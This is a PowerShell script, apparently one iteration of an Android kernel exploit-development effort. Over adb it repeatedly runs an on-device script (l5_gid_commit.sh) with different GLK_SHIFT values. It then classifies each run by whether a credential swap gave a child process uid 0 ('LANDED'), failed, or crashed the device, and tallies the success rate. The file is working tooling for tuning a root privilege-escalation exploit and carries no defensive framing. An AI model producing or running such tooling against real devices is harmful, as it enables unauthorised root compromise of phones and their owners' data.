# Round 94: measure the chain-fault rate by GLK_SHIFT, one write per run
# (U -> cred swap -> S).  A run is classified from the log:
#   landed  : "child uid = 0" or "VICTIM IS uid 0"
#   miss    : "child uid = 65534"
#   fault   : no log / device rebooted
param([int]$PerShift = 2)
$ErrorActionPreference = 'Continue'
$adb = 'adb'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 3; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

$tally = @{ landed = 0; miss = 0; fault = 0 }
foreach ($shift in @('4', '2', '0')) {
    Write-Output "--- GLK_SHIFT=$shift ---"
    for ($n = 1; $n -le $PerShift; $n++) {
        if (-not (Wait-Boot)) { Write-Output "  device never booted"; break }
        $null = & $adb shell "sed -i 's/GLK_SHIFT=.*/GLK_SHIFT=$shift/' /data/local/tmp/l5_gid_commit.sh; sh /data/local/tmp/l5_gid_commit.sh" 2>&1
        Start-Sleep -Seconds 2
        $alive = (& $adb shell "getprop sys.boot_completed" 2>$null) -join ''
        $log = (& $adb shell "cat /data/local/tmp/l5_r93.log 2>/dev/null" 2>$null) -join "`n"
        if (-not $alive -or -not $log -or $log.Length -lt 200) {
            $tally.fault++
            Write-Output "  shift=$shift run=${n}: FAULT (reboot)"
            continue
        }
        if ($log -match 'VICTIM IS uid 0' -or $log -match 'child uid = 0') {
            $tally.landed++
            Write-Output "  shift=$shift run=${n}: *** LANDED uid 0 ***"
            break
        }
        $uid = [regex]::Matches($log, 'child uid = \d+') | Select-Object -Last 1
        $tally.miss++
        Write-Output ("  shift=$shift run=${n}: miss (" + ($(if ($uid) { $uid.Value } else { 'no uid' })) + ")")
    }
}
Write-Output ''
Write-Output ("summary: landed={0} miss={1} fault={2}" -f $tally.landed, $tally.miss, $tally.fault)
